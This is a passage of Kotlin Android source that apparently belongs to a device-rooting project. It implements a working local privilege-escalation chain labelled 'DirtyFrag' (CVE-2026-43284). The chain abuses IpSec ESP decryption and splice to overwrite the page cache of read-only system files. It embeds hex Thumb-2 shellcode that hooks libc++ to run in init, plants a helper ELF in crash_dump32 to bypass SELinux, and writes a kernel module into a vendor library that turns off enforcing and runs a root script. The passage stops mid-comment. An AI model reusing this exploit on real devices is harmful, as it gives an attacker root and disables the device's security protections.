package io.github.ghostlock.dace

import android.content.Context
import android.net.IpSecAlgorithm
import android.net.IpSecManager
import android.net.IpSecTransform
import android.util.Log
import java.io.File
import java.io.RandomAccessFile
import java.net.DatagramSocket
import java.net.InetAddress
import java.security.SecureRandom
import javax.crypto.Cipher
import javax.crypto.spec.SecretKeySpec

/**
 * DirtyFrag (CVE-2026-43284) probe.
 *
 * The point of this class is to answer ONE question with a machine-checkable
 * result, before any of the expensive parts (crash_dump bridge, kernel module,
 * libc++ hook) are ported to this device:
 *
 *     can an ordinary app on dace turn a read-only file's page-cache page into
 *     a writable buffer, using only IpSecManager and splice()?
 *
 * It writes 16 controlled bytes over the first block of a file the app itself
 * owns, then re-reads the file.  If [probe] reports ok=true, the primitive is
 * live on this kernel and the rest of the chain is engineering rather than
 * uncertainty.
 *
 * Why no CAP_NET_ADMIN: the SA is installed by netd on our behalf through
 * IpSecManager.buildTransportModeTransform(); the app only ever touches its own
 * UDP socket.  That is what makes this route interesting on a device where
 * untrusted_app and shell both have CAP_NET_ADMIN outside their bounding set.
 */
object DirtyFrag {
    private const val TAG = "GhostLockDF"

    init {
        runCatching { System.loadLibrary("ghostlock") }
            .onFailure { Log.e(TAG, "loadLibrary(ghostlock): $it") }
    }

    private external fun nativeSendEsp(
        encapPort: Int,
        spi: Int,
        senderPort: Int,
        path: String,
        offset: Int,
        seq: Int,
        iv: ByteArray,
    ): Int

    /** 16 bytes, exactly one AES block. */
    private val DESIRED = "DIRTYFRAG-PROBE!".toByteArray(Charsets.US_ASCII).also {
        require(it.size == 16) { "desired must be 16 bytes, was ${it.size}" }
    }

    /**
     * Run the whole probe and return a single line that can be grepped out of
     * logcat, e.g.
     *
     *   df-probe rc=0 old=4141... after=444952... ok=true
     */
    /** What this app can actually open, measured rather than assumed.
     *  The page-cache primitive only reaches files we can open read-only, so the
     *  carrier for the next stage (libc++ shellcode, the .ko blob) has to come
     *  out of this list.  SELinux rules alone are not enough: `allow
     *  untrusted_app vendor_file dir { read open }` is about directories, and
     *  whether the file class is granted through an attribute is exactly what
     *  nobody should be guessing at.
     */
    fun readable(): String {
        val paths = listOf(
            "/system/lib/libc++.so",
            "/system/lib/libbase.so",
            "/vendor/lib/libbinderdebug.so",
            "/vendor/lib/modules/adsp_loader_dlkm.ko",
            "/apex/com.android.runtime/bin/crash_dump32",
            "/system/etc/selinux/plat_sepolicy.cil",
        )
        val sb = StringBuilder("df-read")
        for (p in paths) {
            val r = runCatching {
                java.io.FileInputStream(p).use { ins ->
                    val b = ByteArray(4)
                    val n = ins.read(b)
                    "ok:$n"
                }
            }.getOrElse { "${it.javaClass.simpleName}" }
            sb.append(' ').append(p.substringAfterLast('/')).append('=').append(r)
        }
        Log.i(TAG, sb.toString())
        return sb.toString()
    }

    fun probe(ctx: Context): String {
        // DEVICE-PROTECTED storage, not ctx.filesDir.  Right after a reboot the
        // watch is still locked, so credential-encrypted /data/user/0 does not
        // exist yet and creating the test file there fails with ENOENT --
        // measured 21:41 on the first clean-boot run, which killed the thread
        // before it reached the interesting part.  DE storage is available
        // before unlock, and the exploit must not depend on the user having
        // unlocked anyway.
        val de = ctx.createDeviceProtectedStorageContext()
        val f = File(de.filesDir, "dftest.bin")
        de.filesDir.mkdirs()
        // 64 KiB, and we patch 8 KiB in: a small file on this device lives
        // INLINE in the f2fs inode (mount shows inline_data), where there is no
        // page-cache page to splice -- measured 21:05, splice() -> EINVAL at
        // offset 0 of a 4 KiB file.  Past the inline limit the file is
        // block-mapped and splice works.
        val OFF = 8192
        f.writeBytes(ByteArray(65536) { 0x41 })
        RandomAccessFile(f, "r").use {
            it.seek(OFF.toLong())
            it.readFully(ByteArray(16))
        }

        var encap: IpSecManager.UdpEncapsulationSocket? = null
        var spiObj: IpSecManager.SecurityParameterIndex? = null
        var transform: IpSecTransform? = null
        try {
            val ipsec = ctx.getSystemService(Context.IPSEC_SERVICE) as IpSecManager
            val loopback = InetAddress.getByName("127.0.0.1")
            encap = ipsec.openUdpEncapsulationSocket()
            spiObj = ipsec.allocateSecurityParameterIndex(loopback)

            val key = ByteArray(32).also { SecureRandom().nextBytes(it) }
            // A free UDP port for the sender; the transform is bound to it so
            // the kernel accepts the encapsulated packet as coming from the SA.
            val senderPort = DatagramSocket(0).use { it.localPort }

            transform = IpSecTransform.Builder(ctx)
                .setEncryption(IpSecAlgorithm(IpSecAlgorithm.CRYPT_AES_CBC, key))
                .setIpv4Encapsulation(encap, senderPort)
                .buildTransportModeTransform(loopback, spiObj)

            val old = ByteArray(16)
            RandomAccessFile(f, "r").use { it.seek(OFF.toLong()); it.readFully(old) }

            // Decryption is P = D(C) xor IV.  Send C = the file's current block
            // and choose IV = D(C) xor desired, and the plaintext written in
            // place is exactly `desired` -- no need to know anything else.
            val aes = Cipher.getInstance("AES/ECB/NoPadding")
            aes.init(Cipher.DECRYPT_MODE, SecretKeySpec(key, "AES"))
            val d = aes.doFinal(old)
            val iv = ByteArray(16) { (d[it].toInt() xor DESIRED[it].toInt()).toByte() }

            val rc = nativeSendEsp(encap.port, spiObj.spi, senderPort, f.absolutePath, OFF, 1, iv)
            Thread.sleep(250)

            val after = ByteArray(16)
            RandomAccessFile(f, "r").use { it.seek(OFF.toLong()); it.readFully(after) }
            val ok = after.contentEquals(DESIRED)
            val line = "df-probe rc=$rc old=${hex(old)} after=${hex(after)} ok=$ok"
            Log.i(TAG, line)
            return line
        } catch (t: Throwable) {
            val line = "df-probe failed: ${t.javaClass.simpleName}: ${t.message}"
            Log.e(TAG, line, t)
            return line
        } finally {
            runCatching { transform?.close() }
            runCatching { spiObj?.close() }
            runCatching { encap?.close() }
        }
    }

    // ---- sentry hook experiment -------------------------------------------
    //
    // The first 4 bytes of std::__1::basic_ostream<char>::sentry::sentry are
    // replaced with a Thumb B.W to a payload that lives in a locale function
    // init never calls.  The payload runs prctl(PR_SET_NAME,"DFHIT"), then
    // re-executes the two instructions it displaced (push {r4,lr}; mov r4,r0)
    // and branches back to sentry+4, so the function behaves exactly as before
    // and the only observable effect is a renamed thread in uid-0 processes.
    //
    // Nothing is written to disk: this is a page-cache edit and a reboot clears
    // it.  Offsets are file offsets, converted from the ELF vaddrs in the pulled
    // libc++.so (sentry 0x442c0 -> 0x432c0).
    //
    // THE PAYLOAD MUST LIVE IN THE SAME 4 KiB PAGE AS THE HOOK.  It used to sit
    // at 0x52528, fourteen pages away, and that was a real defect: the write
    // lands in the page cache only, never dirties the page, and a page that gets
    // evicted comes back from disk with the original bytes -- at which point the
    // branch lands in the middle of some untouched libc++ instruction and the
    // process dies with no prctl trace.  Landing inside page 0x43 makes hook and
    // payload resident together, so one page either holds both or neither.
    //
    // The landing site is basic_istream<wchar_t>::seekg (vaddr 0x440b8, 220
    // bytes).  The page has no zero padding at all -- it is packed with
    // basic_ostream methods -- so a function has to be sacrificed, and a
    // wide-character stream seek is the one nothing on this path calls.
    private const val LIBCXX = "/system/lib/libc++.so"
    private const val SENTRY_OFF = 0x432c0

    // The probe: proves the hook itself works, changes nothing but a thread name.
    // 36 bytes, landing at basic_istream<wchar_t>::seekg (vaddr 0x440b9 -> file
    // 0x430b9; the payload starts one byte earlier, at 0x430b8).
    private const val PROBE_PAYLOAD_OFF = 0x430b8
    private val PROBE_HOOK = byteArrayOf(0xff.toByte(), 0xf7.toByte(), 0xfa.toByte(), 0xbe.toByte())
    private const val PROBE_PAYLOAD_HEX =
        "2de98f100f2005a100220023ac2700dfbde88f1010b5044600f0f8b844464849540000bf"

    // The real stage-2 payload: 312 bytes of Thumb-2.
    //
    //   init main thread --clone--> C1 --fork--> C2 --execcon--> insmod
    //          |                     |
    //          +-> sentry+4          +-> wait4(C2) -> execve(dfh.sh)
    //
    // init has to come back immediately (blocking pid 1's main thread would
    // stall every property handler), insmod has to keep its own process because
    // module_load is only granted to vendor_modprobe, and the handoff script has
    // to run after insmod returns -- that is when the module has finished
    // initialising and enforcing is 0.  Hence two children, not one.
    //
    // This could not be copied from upstream: libcxx.S there is aarch64.  What
    // differs is the syscall table, clone()'s argument order (armv7 swaps tls
    // and child_tid), and the displaced instructions being Thumb
    // (`push {r4,lr}; mov r4,r0`).
    //
    // Landing site is basic_istream<wchar_t>::getline (vaddr 0x43890, 320 bytes,
    // file offset 0x42890).  seekg's 220 bytes were enough for the single-fork
    // version and are not enough now.  The previous choice of a NON-wchar
    // function -- ostream::operator<<(bool), 312 bytes -- is exactly what
    // produced SIGSEGV at fault addr 0x1 on 2026-11-05 19:57: the framework
    // calls <<bool while a process starts, so every process that started while
    // that patch was live jumped into the payload and then into sentry+4 with a
    // bool as the stream pointer.  Stay inside the wide-character istream
    // family: nothing on this device streams wchar_t.
    //
    // Built and verified by work/df32/build.sh (hook target, return branch, all
    // six adr targets and the write() length are asserted mechanically).
    private const val STAGE2_PAYLOAD_OFF = 0x42890
    private val STAGE2_HOOK =
        byteArrayOf(0xff.toByte(), 0xf7.toByte(), 0xe6.toByte(), 0xba.toByte())
    private const val STAGE2_PAYLOAD_HEX =
        "9fb4142700df012841d16ff0630022a1c0220023a1277f0000df002837db0627" +
        "00df11200021002200230024782700df00282cd1022700df00280fd000210022" +
        "0023722700df82b02ea0009000210191694600220b2700dff82700df6ff06300" +
        "0fa10122a1277f0000df13a11622042700df83b016a000901aa0019000200290" +
        "13a0694600220b2700dff82700df9fbc10b5044600f0cebc2f6465762f646600" +
        "2f70726f632f73656c662f617474722f657865630000bf00753a723a76656e64" +
        "6f725f6d6f6470726f62653a733000002f76656e646f722f62696e2f696e736d" +
        "6f6400002f76656e646f722f6c69622f6c696262696e64657264656275672e73" +
        "6f0000bf2f646174612f757365725f64652f302f696f2e6769746875622e6768" +
        "6f73746c6f636b2e646163652f66696c65732f6466682e73680000bf"

    fun hookLibcxx(ctx: Context): String = install(
        ctx, "probe", SENTRY_OFF, PROBE_HOOK, PROBE_PAYLOAD_OFF, hexToBytes(PROBE_PAYLOAD_HEX)
    )

    /**
     * Installs the real payload.  Only meaningful on a clean boot: the payload
     * runs in init (uid 0, tid 1) and the only observable it leaves behind on a
     * failure is /dev/df, which is also its re-entry mutex.
     */
    fun hookLibcxxStage2(ctx: Context): String = install(
        ctx, "stage2", SENTRY_OFF, STAGE2_HOOK, STAGE2_PAYLOAD_OFF, hexToBytes(STAGE2_PAYLOAD_HEX)
    )

    private fun install(
        ctx: Context, tag: String, hookOff: Int, hook: ByteArray, payloadOff: Int, payload: ByteArray
    ): String {
        // Regions are written 16 bytes at a time, so each one has to be a whole
        // number of blocks; the tail is filled with whatever the file already
        // holds instead of zeroes.
        val hookRegion = hook + ByteArray(12)          // hook is 4 bytes, 4+12 = one block
        val pad = (16 - payload.size % 16) % 16
        val payloadRegion = payload + ByteArray(pad)

        val f = File(LIBCXX)
        val oldHook = ByteArray(16)
        val oldPayload = ByteArray(payloadRegion.size)
        runCatching {
            RandomAccessFile(f, "r").use { it.seek(hookOff.toLong()); it.readFully(oldHook) }
            RandomAccessFile(f, "r").use { it.seek(payloadOff.toLong()); it.readFully(oldPayload) }
        }.onFailure { return "df-$tag: cannot read $LIBCXX ($it)" }

        // REFUSE TO SAVE A COPY THAT IS ALREADY OURS.
        //
        // Measured 2026-11-06 02:51: two chains ran (see RunActivity.maybeAutorun)
        // and their install() calls interleaved: the second one read the first
        // one's patch as if it were the original, saved it under
        // df-restore-libcxx.bin, and from then on restorePatches() dutifully
        // restored the hook -- `libc++ sent=21 ok=true` while `dd` at 0x432c0
        // still showed ff f7 e6 ba.  A backup taken from a dirty source is worse
        // than no backup, because it makes the restore look successful.
        if (oldHook.copyOfRange(0, 4).contentEquals(STAGE2_HOOK)) {
            return "df-$tag: already patched (hook present) -- reboot or dfrestore first"
        }
        val payMagic = hexToBytes(STAGE2_PAYLOAD_HEX).copyOfRange(0, 16)
        if (oldPayload.copyOfRange(0, 16).contentEquals(payMagic)) {
            return "df-$tag: already patched (payload present) -- reboot or dfrestore first"
        }

        // Keep the bytes we are about to destroy.  restorePatches() puts them
        // back once the hand-off has run: leaving libc++.so patched means every
        // process that starts afterwards enters a foreign function first, and a
        // soft reboot restarts every process -- so "reversible by reboot" is not
        // good enough when the reboot is the thing being interrupted.
        runCatching {
            java.io.DataOutputStream(
                java.io.BufferedOutputStream(
                    File(ctx.createDeviceProtectedStorageContext().filesDir, RESTORE_LIBC).outputStream()
                )
            ).use { o ->
                o.writeInt(RESTORE_MAGIC)
                o.writeInt(hookOff); o.write(oldHook)
                o.writeInt(payloadOff); o.write(oldPayload)
            }
        }.onFailure { return "df-$tag: cannot save restore data ($it)" }

        val regionHook = hookRegion.copyOfRange(0, 4) + oldHook.copyOfRange(4, 16)
        val regionPayload = payload + oldPayload.copyOfRange(payload.size, payloadRegion.size)

        var encap: IpSecManager.UdpEncapsulationSocket? = null
        var spiObj: IpSecManager.SecurityParameterIndex? = null
        var transform: IpSecTransform? = null
        try {
            val ipsec = ctx.getSystemService(Context.IPSEC_SERVICE) as IpSecManager
            val loopback = InetAddress.getByName("127.0.0.1")
            encap = ipsec.openUdpEncapsulationSocket()
            spiObj = ipsec.allocateSecurityParameterIndex(loopback)
            val key = ByteArray(32).also { SecureRandom().nextBytes(it) }
            val senderPort = DatagramSocket(0).use { it.localPort }
            transform = IpSecTransform.Builder(ctx)
                .setEncryption(IpSecAlgorithm(IpSecAlgorithm.CRYPT_AES_CBC, key))
                .setIpv4Encapsulation(encap, senderPort)
                .buildTransportModeTransform(loopback, spiObj)

            val aes = Cipher.getInstance("AES/ECB/NoPadding")
            aes.init(Cipher.DECRYPT_MODE, SecretKeySpec(key, "AES"))

            var seq = 100
            var sent = 0
            // PAYLOAD FIRST, HOOK LAST.  The other order leaves a window in which
            // sentry already branches to a landing site that still holds the code
            // we are about to replace, so every process that calls into streams
            // during that window runs the old function with foreign arguments.
            // Measured 2026-11-05 18:13: system_server died with SIGSEGV at
            // 0xfffffff4 while the hook was going in ahead of the payload.
            for ((base, region) in listOf(payloadOff to regionPayload, hookOff to regionHook)) {
                var i = 0
                while (i < region.size) {
                    val want = region.copyOfRange(i, i + 16)
                    val old = ByteArray(16)
                    RandomAccessFile(f, "r").use { it.seek((base + i).toLong()); it.readFully(old) }
                    val d = aes.doFinal(old)
                    val iv = ByteArray(16) { (d[it].toInt() xor want[it].toInt()).toByte() }
                    val rc = nativeSendEsp(
                        encap.port, spiObj.spi, senderPort, LIBCXX, base + i, seq++, iv
                    )
                    if (rc != 0) return "df-$tag: send at ${Integer.toHexString(base + i)} rc=$rc"
                    sent++
                    i += 16
                }
            }
            Thread.sleep(300)

            val nowHook = ByteArray(16)
            val nowPayload = ByteArray(payload.size)
            RandomAccessFile(f, "r").use { it.seek(hookOff.toLong()); it.readFully(nowHook) }
            RandomAccessFile(f, "r").use { it.seek(payloadOff.toLong()); it.readFully(nowPayload) }
            val line = "df-$tag sent=$sent hook_ok=${nowHook.contentEquals(regionHook)} " +
                "payload_ok=${nowPayload.contentEquals(payload)} hook=${hex(nowHook.copyOfRange(0, 4))}"
            Log.i(TAG, line)
            // A wrong patch kills init and panics the kernel within milliseconds,
            // taking logcat with it.  Persist the verdict first.
            persist(ctx, line)
            return line
        } catch (t: Throwable) {
            val line = "df-$tag failed: ${t.javaClass.simpleName}: ${t.message}"
            Log.e(TAG, line, t)
            return line
        } finally {
            runCatching { transform?.close() }
            runCatching { spiObj?.close() }
            runCatching { encap?.close() }
        }
    }

    // ---- steps 2 and 3: the crash_dump bridge ------------------------------
    //
    // Everything above writes into a file this process can open itself.  A
    // vendor_file is different: untrusted_app is denied on it, so the page that
    // has to end up in the socket cannot be produced by us.  Upstream writes a
    // small static ELF ("splicehelper") to offset 0 of crash_dump32; the file
    // keeps its crash_dump_exec label, so exec'ing it transitions into the
    // crash_dump domain, which *is* allowed to open vendor_file.
    //
    // The helper is aarch64, ET_EXEC, no PT_INTERP.  It is loaded by the kernel
    // directly -- no linker64 involved -- which is why it does not have to be
    // rebuilt for this 32-bit userspace.
    private const val CRASH_DUMP = "/apex/com.android.runtime/bin/crash_dump32"
    private const val RESTORE_LIBC = "df-restore-libcxx.bin"
    private const val RESTORE_HELPER = "df-restore-helper.bin"
    private const val RESTORE_MAGIC = 0x44465231     // "DFR1"
    private const val HELPER_ASSET = "splicehelper"

    // Candidates for the vendor_file the module gets written into.  Order is
    // "least likely to be mapped by anything on this watch" first: the camera
    // service does not exist on dace, and libbinderdebug is a debug helper.
    // Everything here is vendor_file-labelled, so module_load accepts it, and
    // pickCarrier() filters by "large enough", measured through the bridge.
    private val CARRIERS = listOf(
        "/vendor/lib/libbinderdebug.so",
        "/vendor/lib/android.frameworks.cameraservice.device@2.1.so",
        "/vendor/lib/android.frameworks.cameraservice.service@2.2.so",
        "/vendor/lib/android.frameworks.sensorservice@1.0.so",
        "/vendor/lib/android.hardware.audio.common@7.1-util.so",
    )
    private const val KO_ASSET = "dfr0.ko"
    private const val HANDOFF_PATH = "/data/user_de/0/io.github.ghostlock.dace/files/dfh.sh"

    private external fun nativeReadViaHelper(
        helper: String, target: String, offset: Int
    ): ByteArray?

    /** Double-fork so the grandchild is reparented to init; its exit is what
     *  makes init's main thread log (and therefore call the hooked sentry). */
    private external fun nativeSpawnOrphan(): Int

    fun spawnOrphan(): Int = nativeSpawnOrphan()

    private external fun nativeSendEspViaHelper(
        encapPort: Int, spi: Int, senderPort: Int,
        helper: String, target: String, offset: Int, seq: Int, iv: ByteArray,
    ): Int

    /** IpSec transform + the AES block operation, reused across a batch. */
    private class Esp(ctx: Context) {
        private val ipsec = ctx.getSystemService(Context.IPSEC_SERVICE) as IpSecManager
        private val encap: IpSecManager.UdpEncapsulationSocket
        private val spiObj: IpSecManager.SecurityParameterIndex
        private val transform: IpSecTransform
        private val senderPort: Int
        private val aes: Cipher
        private var seq = 500

        init {
            val loopback = InetAddress.getByName("127.0.0.1")
            encap = ipsec.openUdpEncapsulationSocket()
            spiObj = ipsec.allocateSecurityParameterIndex(loopback)
            val key = ByteArray(32).also { SecureRandom().nextBytes(it) }
            senderPort = DatagramSocket(0).use { it.localPort }
            transform = IpSecTransform.Builder(ctx)
                .setEncryption(IpSecAlgorithm(IpSecAlgorithm.CRYPT_AES_CBC, key))
                .setIpv4Encapsulation(encap, senderPort)
                .buildTransportModeTransform(loopback, spiObj)
            aes = Cipher.getInstance("AES/ECB/NoPadding")
            aes.init(Cipher.DECRYPT_MODE, SecretKeySpec(key, "AES"))
        }

        fun iv(old: ByteArray, want: ByteArray): ByteArray {
            val d = aes.doFinal(old)
            return ByteArray(16) { (d[it].toInt() xor want[it].toInt()).toByte() }
        }

        fun send(path: String, off: Int, iv: ByteArray): Int =
            nativeSendEsp(encap.port, spiObj.spi, senderPort, path, off, seq++, iv)

        fun sendVia(helper: String, path: String, off: Int, iv: ByteArray): Int =
            nativeSendEspViaHelper(encap.port, spiObj.spi, senderPort, helper, path, off, seq++, iv)

        fun close() {
            runCatching { transform.close() }
            runCatching { spiObj.close() }
            runCatching { encap.close() }
        }
    }

    /**
     * Step 2: put the helper at offset 0 of crash_dump32.
     *
     * The whole file does not have to be replaced -- an ELF header at offset 0
     * is enough for the kernel to load *that* program, and the tail of the
     * original file is never addressed by the new headers.
     *
     * Reversible by reboot: this is a page-cache edit, nothing on disk changes.
     */
    fun bridgeInstall(ctx: Context): String {
        val blob = runCatching { ctx.assets.open(HELPER_ASSET).use { it.readBytes() } }
            .getOrElse { return "df-bridge: asset $HELPER_ASSET: $it" }
        if (blob.size < 64) return "df-bridge: helper asset is ${blob.size} bytes"

        val f = File(CRASH_DUMP)
        // Save the head we are about to overwrite: crash_dump32 is the collector
        // for EVERY 32-bit crash, and while our helper sits there the tombstone
        // path is dead ("crash_dump helper failed to exec") -- which is precisely
        // the evidence needed when a later step goes wrong.  Unlike vendor_file,
        // this path is readable by the app, so the copy costs nothing but a file.
        val head = ByteArray(blob.size)
        runCatching {
            RandomAccessFile(f, "r").use { it.seek(0); it.readFully(head) }
            // Same trap as libc++: if the head we just read IS our helper, a
            // previous attempt already won and saving it would make restore a
            // no-op that reports success.
            if (head.contentEquals(blob)) {
                return "df-bridge: crash_dump32 already carries the helper -- reboot first"
            }
            java.io.DataOutputStream(
                java.io.BufferedOutputStream(
                    File(ctx.createDeviceProtectedStorageContext().filesDir, RESTORE_HELPER).outputStream()
                )
            ).use { o -> o.writeInt(RESTORE_MAGIC); o.write(head) }
        }.onFailure { return "df-bridge: cannot save $CRASH_DUMP head ($it)" }

        val pad = (16 - blob.size % 16) % 16
        val oldTail = ByteArray(pad)
        runCatching {
            RandomAccessFile(f, "r").use { it.seek(blob.size.toLong()); it.readFully(oldTail) }
        }.getOrElse { return "df-bridge: cannot read $CRASH_DUMP ($it)" }
        val region = blob + oldTail

        val esp = runCatching { Esp(ctx) }.getOrElse { return "df-bridge: ipsec: $it" }
        try {
            var i = 0
            while (i < region.size) {
                val want = region.copyOfRange(i, i + 16)
                val old = ByteArray(16)
                RandomAccessFile(f, "r").use { it.seek(i.toLong()); it.readFully(old) }
                val rc = esp.send(CRASH_DUMP, i, esp.iv(old, want))
                if (rc != 0) return "df-bridge: send at 0x${i.toString(16)} rc=$rc"
                i += 16
            }
            Thread.sleep(250)
            // Compare the whole region, not just the ELF magic: a datagram that
            // silently failed mid-way would still leave a valid header.
            val now = ByteArray(region.size)
            RandomAccessFile(f, "r").use { it.seek(0); it.readFully(now) }
            val line = "df-bridge: helper ${blob.size} B written, all_ok=" +
                now.contentEquals(region) + " magic=${hex(now.copyOfRange(0, 4))}"
            Log.i(TAG, line)
            persist(ctx, line)
            return line
        } finally {
            esp.close()
        }
    }

    /**
     * Steps 2+3 dry run: ask the patched crash_dump32 to read 16 bytes of a
     * vendor_file.  Bytes coming back means the exec worked, the domain
     * transition happened, and crash_dump can open vendor_file -- i.e. the only
     * thing left for step 3 is to call the same thing with a write.
     */
    fun bridgeRead(ctx: Context): String {
        val need = koBytes(ctx)?.size ?: return "df-bridge-read: cannot read $KO_ASSET"
        val sb = StringBuilder("df-bridge-read:")
        var any = false
        for (p in CARRIERS) {
            val head = nativeReadViaHelper(CRASH_DUMP, p, 0)
            val tail = nativeReadViaHelper(CRASH_DUMP, p, need - 16)
            if (head != null) any = true
            sb.append(' ').append(p.substringAfterLast('/'))
                .append(":head=").append(if (head == null) "no" else hex(head.copyOfRange(0, 2)))
                .append(",tail=").append(if (tail == null) "no" else "ok")
        }
        val line = if (any) sb.toString()
                   else "df-bridge-read: FAILED on every carrier -- see logcat for helper exit codes"
        Log.i(TAG, line)
        persist(ctx, line)
        return line
    }

    /** The first carrier that is at least as large as the module, measured
     *  through the bridge (the only domain that can see vendor_file). */
    private fun pickCarrier(need: Int): String? =
        CARRIERS.firstOrNull { nativeReadViaHelper(CRASH_DUMP, it, need - 16) != null }

    private fun koBytes(ctx: Context): ByteArray? =
        runCatching { ctx.assets.open(KO_ASSET).use { it.readBytes() } }.getOrNull()

    /**
     * Step 3: replace the first bytes of the vendor_file carrier with the module.
     *
     * Two things here are not free:
     *  - the IV needs the file's *current* content, and we cannot read it, so
     *    every 16-byte block costs one exec of the helper in read mode;
     *  - the carrier has to be at least as large as the module, otherwise the
     *    tail is past EOF and silently never becomes page cache.  That is checked
     *    first (one read at size-16) rather than discovered later as
     *    "insmod: invalid module format".
     */
    fun bridgeWriteCarrier(ctx: Context): String {
        val blob = koBytes(ctx) ?: return "df-ko: cannot read asset $KO_ASSET"
        if (blob.size < 1024) return "df-ko: module asset is ${blob.size} bytes"
        val pad = (16 - blob.size % 16) % 16
        val region = blob + ByteArray(pad)

        val carrier = pickCarrier(region.size)
            ?: return "df-ko: no carrier is at least ${region.size} B"

        val esp = runCatching { Esp(ctx) }.getOrElse { return "df-ko: ipsec: $it" }
        try {
            var i = 0
            while (i < region.size) {
                val want = region.copyOfRange(i, i + 16)
                val old = nativeReadViaHelper(CRASH_DUMP, carrier, i)
                    ?: return "df-ko: bridge read at 0x${i.toString(16)} failed (${i / 16} blocks in)"
                val rc = esp.sendVia(CRASH_DUMP, carrier, i, esp.iv(old, want))
                if (rc != 0) return "df-ko: send at 0x${i.toString(16)} rc=$rc"
                i += 16
            }
            Thread.sleep(250)
            val head = nativeReadViaHelper(CRASH_DUMP, carrier, 0)
            val tail = nativeReadViaHelper(CRASH_DUMP, carrier, region.size - 16)
            val line = "df-ko: ${blob.size} B -> $carrier, head_ok=" +
                (head != null && head.contentEquals(region.copyOfRange(0, 16))) +
                " tail_ok=" +
                (tail != null && tail.contentEquals(region.copyOfRange(region.size - 16, region.size)))
            Log.i(TAG, line)
            persist(ctx, line)
            return line
        } finally {
            esp.close()
        }
    }

    /**
     * The whole chain, in the order that matters: the module has to be in the
     * carrier before the hook goes in, and the orphan has to be spawned right
     * after that -- the payload opens the carrier the moment init calls sentry,
     * and a page reclaimed in between would come back as the original .so.
     *
     * `log` is the caller's sink: RunActivity writes it to the payload log so
     * the run screen shows it.  Running this from anywhere else gives logcat
     * only, which is exactly the mistake that made the first device runs
     * unreadable.
     */
    /**
     * Written to DE storage before the module fires; the module's usermodehelper
     * execs it as `/system/bin/sh <path>` with uid 0, after enforcing is already
     * 0.  Its first line must therefore be a redirection: the helper's stdout
     * has nowhere to go otherwise (measured 2026-11-05: insmod's own error
     * message landed in an fd that SELinux denied, and was lost).
     *
     * This is the whole reason the handoff lives here and not in the module:
     * the kernel only has to know one path.
     */
    /**
     * The script the payload execs once the module has cleared enforcing.
     *
     * The path is not a choice: `work/df32/payload32.S` has it baked in
     * (`s_script`), because the payload has no way to learn a path at run time
     * and no room to build one.  So this function checks that the app's
     * device-protected files dir really resolves to the path in the blob and
     * says so when it does not -- otherwise the failure mode is "the chain ran
     * and nothing happened", which has cost days before.
     */
    /**
     * Put libc++.so and crash_dump32 back the way they were.
     *
     * Both were patched in the page cache and both used to stay patched after a
     * successful run.  That is wrong for two separate reasons:
     *
     *   * the hook turns `sentry` into a jump into our payload for EVERY process
     *     that constructs an ostream sentry.  Non-init callers fail the gate,
     *     replay the displaced instructions and return, so it is invisible --
     *     until the day it is not, and then it is invisible in the other sense;
     *   * crash_dump32 is the collector for every 32-bit crash.  With the helper
     *     sitting there, `Fatal signal 6` is followed by `crash_dump helper
     *     failed to exec` and the tombstone is simply gone -- measured
     *     2026-11-06 01:21, while a boot loop was in progress, i.e. exactly when
     *     it was needed and exactly why that loop could not be diagnosed.
     *
     * Order matters.  libc++: the HOOK goes back first, so nothing can branch
     * into a payload that is about to become a wide-character istream again.
     * crash_dump32: descending, so the ELF header -- the thing that makes the
     * file executable at all -- is written last.  Every block is read back and
     * compared before the next one goes in, which is possible here because the
     * app can open this file (unlike vendor_file, which is why steps 2 and 3
     * need the bridge at all).
     */
    fun restorePatches(ctx: Context): String {
        val de = ctx.createDeviceProtectedStorageContext()

        val libc = runCatching {
            java.io.DataInputStream(
                java.io.BufferedInputStream(File(de.filesDir, RESTORE_LIBC).inputStream())
            ).use { i ->
                require(i.readInt() == RESTORE_MAGIC) { "bad magic" }
                val hookOff = i.readInt()
                val hook = ByteArray(16).also { i.readFully(it) }
                val payOff = i.readInt()
                Triple(hookOff, hook, payOff to i.readBytes())
            }
        }.getOrElse { return "df-restore: libc++ copy unusable ($it)" }
        val hookOff = libc.first
        val hook = libc.second
        val payOff = libc.third.first
        val payBytes = libc.third.second

        val esp = runCatching { Esp(ctx) }.getOrElse { return "df-restore: ipsec: $it" }
        try {
            val f = File(LIBCXX)
            var sent = 0
            for ((base, bytes) in listOf(hookOff to hook, payOff to payBytes)) {
                var o = 0
                while (o < bytes.size) {
                    val want = bytes.copyOfRange(o, o + 16)
                    val cur = ByteArray(16)
                    RandomAccessFile(f, "r").use { it.seek((base + o).toLong()); it.readFully(cur) }
                    val rc = esp.send(LIBCXX, base + o, esp.iv(cur, want))
                    if (rc != 0) return "df-restore: libc++ send at ${Integer.toHexString(base + o)} rc=$rc"
                    o += 16
                    sent++
                }
            }
            Thread.sleep(250)
            val hookNow = ByteArray(16)
            val payNow = ByteArray(payBytes.size)
            RandomAccessFile(f, "r").use { it.seek(hookOff.toLong()); it.readFully(hookNow) }
            RandomAccessFile(f, "r").use { it.seek(payOff.toLong()); it.readFully(payNow) }
            val libcOk = hookNow.contentEquals(hook) && payNow.contentEquals(payBytes)

            // 2192 is a whole number of blocks (137), so there is no tail to pad.
            val head = runCatching {
                java.io.DataInputStream(
                    java.io.BufferedInputStream(File(de.filesDir, RESTORE_HELPER).inputStream())
                ).use { i ->
                    require(i.readInt() == RESTORE_MAGIC) { "bad magic" }
                    i.readBytes()
                }
            }.getOrElse { return "df-restore: libc++ ok=$libcOk, crash_dump32 copy unusable ($it)" }

            val cd = File(CRASH_DUMP)
            var blocks = 0
            var failAt = -1
            var off = head.size - 16
            while (off >= 0) {
                val want = ByteArray(16)
                head.copyOfRange(off, off + 16).copyInto(want)
                val cur = ByteArray(16)
                RandomAccessFile(cd, "r").use { it.seek(off.toLong()); it.readFully(cur) }
                val rc = esp.send(CRASH_DUMP, off, esp.iv(cur, want))
                if (rc != 0) { failAt = off; break }
                val back = ByteArray(16)
                RandomAccessFile(cd, "r").use { it.seek(off.toLong()); it.readFully(back) }
                if (!back.contentEquals(want)) { failAt = off; break }
                off -= 16
                blocks++
            }
            val line = "df-restore: libc++ sent=$sent ok=$libcOk | crash_dump32 blocks=$blocks/137" +
                (if (failAt >= 0) " FAILED at 0x${Integer.toHexString(failAt)}" else " all_ok")
            Log.i(TAG, line)
            persist(ctx, line)
            return line
        } finally {
            esp.close()
        }
    }

    /**
     * Has this boot already spent its one shot?
     *
     * The payload's mutex is `O_CREAT|O_EXCL` on /dev/df, so a second run cannot
     * do anything at all -- the openat just fails and the payload returns.  The
